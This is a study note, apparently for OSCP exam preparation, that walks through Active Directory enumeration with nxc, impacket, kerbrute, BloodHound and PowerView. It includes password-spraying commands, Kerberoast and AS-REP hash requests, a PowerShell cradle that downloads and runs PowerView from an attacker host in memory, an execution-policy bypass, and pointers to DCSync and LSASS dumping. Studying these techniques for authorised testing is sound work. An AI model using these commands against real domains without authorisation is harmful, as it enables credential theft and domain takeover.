---
aliases: [AD Enumeration, Enumeration]
tags: [oscp, ad, enumeration]
---
# Index

## When

You have AD credentials and need to enumerate the domain. Start from Kali with `nxc`; drop to the host with PowerView only when needed.

> The initial credentials of the exam are **domain** credentials: LDAP, SMB and Kerberos accept them on the DC directly. You do not need a shell on any host to enumerate the domain.

## Goal

Find users, groups, computers, shares, SPNs and ACL edges, then turn the interesting ones into an attack.

## Order of work

Follow this order during the exam. Each step is cheaper than the next one.

| # | Step | Where | Why |
| --- | --- | --- | --- |
| 1 | `nxc smb <range>` | Kali | who is local admin (`Pwn3d!`), which hosts answer |
| 2 | `nxc ldap <dc> --users --groups --computers --pass-pol` | Kali | the whole domain picture in one command |
| 3 | `bloodhound-python -c All` | Kali | shortest paths to Domain Admin |
| 4 | attack from the path | Kali | Kerberoast, AS-REP, ACL, LAPS |
| 5 | PowerView on the host | target | only for ACL detail, confirmation, or when `nxc` is blocked |

> Do not spend time enumerating manually what `nxc` already gives you. The manual part is a fallback, not the first step.

## Checklist

- [ ] Domain users, and who is logged on where
- [ ] Domain groups, including nested groups
- [ ] Domain computers
- [ ] Shares, especially `SYSVOL` and `NETLOGON`
- [ ] Service Principal Names (SPN)
- [ ] Object permissions (ACL)
- [ ] Local admin rights on the host

## Step 1 — From Kali (preferred)

### Everything at once

```shell
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --users --groups --computers --pass-pol
```

> One command for the whole domain picture. `--pass-pol` gives the lockout threshold before you spray.

### Users, groups, computers

```shell
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --users
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --groups
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --groups "Domain Admins"
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --computers
```

> `--users-export users.txt` writes the list to a file, ready for spraying. `--active-users` filters out disabled accounts.

```shell
impacket-GetADUsers -all -dc-ip <dc-ip> <domain>/<user>:'<pass>'
```

> Lists every user with `pwdLastSet` and `lastLogon`: useful to spot accounts that never log in or never changed the password.

### Users without credentials

```shell
kerbrute userenum -d <domain> --dc <dc-ip> users.txt
kerbrute passwordspray -d <domain> --dc <dc-ip> users.txt '<password>'

impacket-GetNPUsers -dc-ip <dc-ip> -usersfile users.txt -no-pass <domain>/
```

> Kerberos instead of SMB: quieter, and it works when SMB is filtered. `userenum` needs no credentials. Check the lockout policy before spraying. Full reference: [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/kerbrute|kerbrute]].

> No kerbrute binary for your architecture (arm64)? `GetNPUsers` sends the same AS-REQ without pre-auth: a hash = valid and roastable, `KDC_ERR_PREAUTH_REQUIRED` = valid, `KDC_ERR_C_PRINCIPAL_UNKNOWN` = not a user. Details: [[OSCP/TTP/🗄️ Active Directory/Credential Access/AS-REP Roasting|AS-REP Roasting]].

### Raw LDAP queries

When the built-in flags are not enough, query the directory directly. The third argument is the list of attributes to return; an empty string returns all of them.

```shell
# authenticated, specific attributes
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --query "(sAMAccountName=Administrator)" "sAMAccountName objectClass pwdLastSet"

# every user with pre-authentication disabled (AS-REP roastable)
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --query "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))" "sAMAccountName"

# passwords left in the description field
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --query "(objectClass=user)" "sAMAccountName description" | grep -i pass
```

> The `userAccountControl` filter uses the LDAP bitwise matching rule `1.2.840.113556.1.4.803`. `4194304` is `DONT_REQ_PREAUTH`; `65536` is `PASSWD_NOTREQD`.

> Use `--query` for a specific attribute or a filter the built-in flags do not cover. For users, groups and computers, `--users`/`--groups`/`--computers` are faster and already formatted.

### Logged-on users

```shell
nxc smb <ip> -u <user> -p '<pass>' --sessions
```

> The remote equivalent of `Get-NetSession`. Run it on every host where you have credentials. A Domain Admin session on a workstation is a direct path.

### Shares

```shell
nxc smb <ip> -u <user> -p '<pass>' --shares
nxc smb <ip> -u <user> -p '<pass>' --shares READ,WRITE
nxc smb <ip> -u <user> -p '<pass>' -M spider_plus
```

> `--shares` shows the permissions per share, `READ,WRITE` filters to the useful ones. `spider_plus` lists every readable file: add `-o DOWNLOAD_FLAG=True` to pull them.

```shell
smbclient -L //<ip> -U '<domain>/<user>%<pass>'
smbclient //<ip>/<share> -U '<domain>/<user>%<pass>' -c 'recurse ON; ls'
```

> `smbclient` is the fallback when NetExec is not available or the share needs interactive browsing.

### Service Principal Names

```shell
impacket-GetUserSPNs -dc-ip <dc-ip> <domain>/<user>:'<pass>'
```

> Lists the accounts with an SPN. Add `-request` to get the hashes directly: see [[OSCP/TTP/🗄️ Active Directory/Credential Access/Kerberoasting|Kerberoasting]].

### Object permissions (ACL)

```shell
impacket-dacledit -action read -target <object> -principal <user> -dc-ip <dc-ip> <domain>/<user>:'<pass>'
```

> Reads the DACL of an object and shows the ACEs in readable form, without PowerView.

```shell
bloodhound-python -d <domain> -u <user> -p '<pass>' -ns <dc-ip> -c All
```

> The fastest way to see every ACL edge at once. Mark your user and hosts as Owned, then run **Shortest Paths to Domain Admins**.

## Step 2 — From the host (fallback)

Use this when `nxc` is blocked, when you need an ACL detail, or to confirm a BloodHound edge.

### Tools

- [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/net.exe|net.exe]] — built-in, no upload
- [[Powerview.ps1|Powerview.ps1]] — the main enumeration script
- [[LDAPSearch.ps1|LDAPSearch.ps1]] — raw LDAP queries
- [[PsLoggedOn.exe|PsLoggedOn.exe]] — who is logged on

> **PowerView is required** for every `Get-Net*`, `Find-DomainShare`, `Get-ObjectAcl` and `Convert-ADName` command below. Without it loaded, those commands do not exist and PowerShell returns "not recognized".
>
> `net.exe`, `setspn` and `PsLoggedOn.exe` work without it.

### Load PowerView

```powershell
# from a local copy
. .\PowerView.ps1

# or in memory, without touching disk
IEX (New-Object Net.WebClient).DownloadString('http://<your-ip>/PowerView.ps1')
```

```powershell
Get-Command Get-NetUser        # confirm it is loaded
```

> The dot at the start (`. .\PowerView.ps1`) is required: it loads the functions into the current session. Running `.\PowerView.ps1` alone executes the file and the functions disappear.

> If the execution policy blocks the script: `powershell -ep bypass` or `Set-ExecutionPolicy -Scope Process Bypass`.

### Domain and LDAP path

```powershell
$PDC = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain().PdcRoleOwner.Name
$DN = ([adsi]'').distinguishedName
$LDAP = "LDAP://$PDC/$DN"
$LDAP
```

```text
LDAP://DC01.corp.com/DC=corp,DC=com
```

> Gives the PDC name and the base DN. Every LDAP query in this note starts from this path.

### Users, groups, computers

```powershell
net user /domain
net group /domain
net group "Domain Admins" /domain
net group "Domain Computers" /domain
```

```powershell
Get-NetUser | select samaccountname,description,lastlogon
Get-NetGroup -GroupName *admin*
Get-NetComputer | select dnshostname,operatingsystem
```

> PowerView required for the second block.

> `net group "Domain Admins" /domain` lists the members of the group. Nested groups need `Get-NetGroupMember -Recurse`.

### Logged-on users

```powershell
.\PsLoggedOn.exe -accepteula \\<host>
```

```powershell
Get-NetSession -ComputerName <host>
```

> PowerView required for `Get-NetSession`. A Domain Admin logged on to a workstation is a direct path: dump LSASS there.

### Shares

```powershell
net view \\<host>
```

```powershell
Find-DomainShare -CheckShareAccess
```

> PowerView required for `Find-DomainShare`. `SYSVOL` and `NETLOGON` are readable by every domain user: look for scripts with credentials.

### Service Principal Names (SPN)

An SPN uniquely identifies a service instance. Enumerating SPNs reveals services and their accounts without a network scan.

```powershell
setspn -L <domain-user>
```

```powershell
Get-NetUser -SPN | select samaccountname,serviceprincipalname
```

> PowerView required for `Get-NetUser`. Accounts with an SPN are Kerberoastable. Service accounts are often in privileged groups, and `LocalSystem`, `LocalService` and `NetworkService` are the usual contexts.

### Object permissions

An object has permissions applied through *Access Control Entries* (ACE). The ACEs make up the *Access Control List* (ACL).

**ACL validation:**

1. The user sends an *access token* (identity and permissions) with the request.
2. The target object validates the token against its ACL.

**Interesting permissions**

```text
GenericAll          full control on the object
GenericWrite        edit certain attributes
WriteOwner          change ownership of the object
WriteDACL           edit the ACEs applied to the object
AllExtendedRights   change or reset password, etc.
ForceChangePassword change the password without knowing the old one
Self                add yourself to a group (self-membership)
```

**Enumerate with PowerView**

> PowerView required.

```powershell
# ActiveDirectoryRights = the permission, SecurityIdentifier = who has it
Get-ObjectAcl -Identity <object>

Get-ObjectAcl -Identity "<object>" | ? {$_.ActiveDirectoryRights -eq "<permission>"} | select SecurityIdentifier,ActiveDirectoryRights
```

> The second form answers "who has this permission on this object". Run it for every object you own or can write to.

**Translate a SID into a name**

> PowerView required.

```powershell
Convert-ADName <SID>
"<SID>", "<SID>", "<SID>" | Convert-ADName
```

> `Get-ObjectAcl` returns SIDs, not names. Translate them before deciding whether the edge is useful.

## Next

| Finding | Go to |
| --- | --- |
| Account with an SPN | [[OSCP/TTP/🗄️ Active Directory/Credential Access/Kerberoasting\|Kerberoasting]] |
| Pre-auth disabled | [[AS-REP Roasting\|AS-REP Roasting]] |
| `GenericAll` / `GenericWrite` | targeted Kerberoast, password reset, Shadow Credentials |
| `ForceChangePassword` | `net user <user> <pass> /domain` |
| `WriteDACL` | grant yourself DCSync, then [[DCSync\|DCSync]] |
| Credentials in a share | reuse them, then re-run `nxc smb` |
| Domain Admin session on a host | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS\|LSASS]] dump |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Playbook|Assumed Breach]] — the full playbook
- [[Powerview.ps1|Powerview.ps1]]
- [[Bloodhound|Bloodhound]]
- [[Notes Theory|Notes Theory]]

## References

- https://wadcoms.github.io/
